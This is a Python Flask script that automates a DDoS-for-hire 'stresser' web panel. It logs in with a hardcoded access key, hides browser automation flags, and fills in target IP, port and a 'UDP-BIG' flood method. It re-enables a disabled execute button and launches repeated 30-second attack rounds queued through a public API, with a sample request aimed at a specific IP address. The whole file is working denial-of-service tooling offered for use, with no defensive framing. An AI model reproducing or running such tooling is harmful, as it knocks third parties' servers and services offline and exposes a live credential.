from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.edge.service import Service
from selenium.webdriver.edge.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.microsoft import EdgeChromiumDriverManager
import time
import threading
import queue
import sys
import os

app = Flask(__name__)
task_queue = queue.Queue()

# --- CONFIG ---
BASE_URL = "https://retrostress.net"
ACCESS_KEY = "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119"

# Windows RDP paths for Microsoft Edge
EDGE_PATHS = [
    "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
    "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
    os.path.expanduser("~\\AppData\\Local\\Microsoft\\Edge\\Application\\msedge.exe")
]

def find_edge_path():
    for path in EDGE_PATHS:
        if os.path.exists(path):
            return path
    return None

driver = None
wait = None

def setup_browser():
    """Setup Edge browser for RDP (VISIBLE)"""
    edge_path = find_edge_path()
    if not edge_path:
        raise Exception("Microsoft Edge not found! Please install Edge.")
    
    edge_options = Options()
    # REMOVED headless - we want visible windows on RDP
    # edge_options.add_argument("--headless=new")
    edge_options.add_argument("--no-sandbox")
    edge_options.add_argument("--disable-dev-shm-usage")
    edge_options.add_argument("--window-size=1920,1080")
    edge_options.add_argument("--disable-blink-features=AutomationControlled")
    edge_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    edge_options.add_argument("--disable-gpu")
    edge_options.binary_location = edge_path
    
    service = Service(EdgeChromiumDriverManager().install())
    driver = webdriver.Edge(service=service, options=edge_options)
    return driver

def init_session():
    global driver, wait
    print("[*] Initializing Session on RDP...")
    
    driver = setup_browser()
    wait = WebDriverWait(driver, 30)
    
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    try:
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.send_keys(ACCESS_KEY)
        print("[+] Access key entered")
        time.sleep(2)
        
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        time.sleep(10)
        driver.get(f"{BASE_URL}/panel")
        time.sleep(5)
        print("[+] Panel loaded - Edge window visible on RDP!")
        return True
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def clear_field(element):
    element.click()
    element.send_keys(Keys.CONTROL + "a")
    element.send_keys(Keys.BACKSPACE)
    time.sleep(0.2)

def launch_attack(target_ip, target_port, duration):
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    driver.get(f"{BASE_URL}/panel")
    time.sleep(3)
    
    # Remove overlays
    driver.execute_script("""
        var overlays = document.querySelectorAll('.mud-overlay');
        overlays.forEach(el => el.remove());
    """)
    time.sleep(0.5)
    
    # Fill IP
    ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
    clear_field(ip_input)
    ip_input.send_keys(target_ip)
    
    # Fill Port
    port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
    clear_field(port_input)
    port_input.send_keys(str(target_port))
    time.sleep(0.5)
    
    # Select UDP
    udp_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'ALL')]")
    for btn in udp_btns:
        if "ALL" in btn.text:
            driver.execute_script("arguments[0].click();", btn)
            break
    time.sleep(0.5)
    
    # Select method
    method_inputs = driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
    if method_inputs:
        clear_field(method_inputs[0])
        method_inputs[0].send_keys("UDP-BIG")
        time.sleep(0.5)
        method_inputs[0].send_keys(Keys.ENTER)
    time.sleep(0.5)
    
    # Set duration
    duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
    if len(duration_inputs) > 1:
        clear_field(duration_inputs[1])
        duration_inputs[1].send_keys(str(duration))
    time.sleep(0.5)
    
    # Click execute
    execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
    driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
    time.sleep(0.5)
    driver.execute_script("arguments[0].click();", execute_btn)
    
    print(f"[✓] Attack sent via Edge on RDP!")
    return True

def worker():
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print(f"Browser: Microsoft Edge (visible on RDP)")
        print("="*60)
        
        try:
            rounds = max(1, int(total_time) // 30)
            
            for round_num in range(rounds):
                print(f"\n[*] Round {round_num + 1}/{rounds}")
                
                success = launch_attack(target_ip, target_port, 30)
                
                if success and round_num < rounds - 1:
                    print(f"[*] Waiting 30 seconds before next round...")
                    time.sleep(30)
                    
            print(f"\n[✓] Attack completed on {target_ip}:{target_port}!")
            
        except Exception as e:
            print(f"[-] Error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not requested_time:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    task_queue.put((ip, port, requested_time))
    rounds = max(1, int(requested_time) // 30)
    
    return jsonify({
        "status": "Attack Queued",
        "message": "Attack added to queue - Watch your RDP screen!",
        "ip": ip,
        "port": port,
        "duration": int(requested_time),
        "rounds": rounds,
        "browser": "Microsoft Edge (visible)",
        "rdp_mode": "You will see Edge windows opening!",
        "queue_position": task_queue.qsize(),
        "developer": "@Atinnn_00"
    })

@app.route('/health', methods=['GET'])
def health():
    edge_path = find_edge_path()
    return jsonify({
        "status": "healthy",
        "platform": "Windows RDP",
        "browser": "Microsoft Edge",
        "edge_path": edge_path,
        "queue_size": task_queue.qsize(),
        "session_active": driver is not None
    })

@app.route('/relog', methods=['GET'])
def relog():
    """Force re-login"""
    global driver, wait
    try:
        if driver:
            driver.quit()
    except:
        pass
    init_session()
    return jsonify({"status": "Re-logged successfully"})

if __name__ == "__main__":
    print("="*60)
    print("RETROSTRESS API - RDP EDGE VERSION (VISIBLE WINDOWS)")
    print("="*60)
    
    edge_path = find_edge_path()
    if edge_path:
        print(f"\n📁 Microsoft Edge: {edge_path}")
        print("✅ Edge will open VISIBLE windows on your RDP!")
    else:
        print("\n❌ Microsoft Edge not found!")
        print("📥 Download from: https://www.microsoft.com/edge")
        sys.exit(1)
    
    if not init_session():
        print("[-] Failed to initialize")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=20.198.76.208&port=28828&time=180'")
    print("\n🪟 WHAT YOU'LL SEE ON RDP:")
    print("   → Microsoft Edge window will open")
    print("   → Form will be filled automatically")
    print("   → Attack will execute")
    print("   → Window will stay open for 30 seconds")
    print("   → Next round starts automatically")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)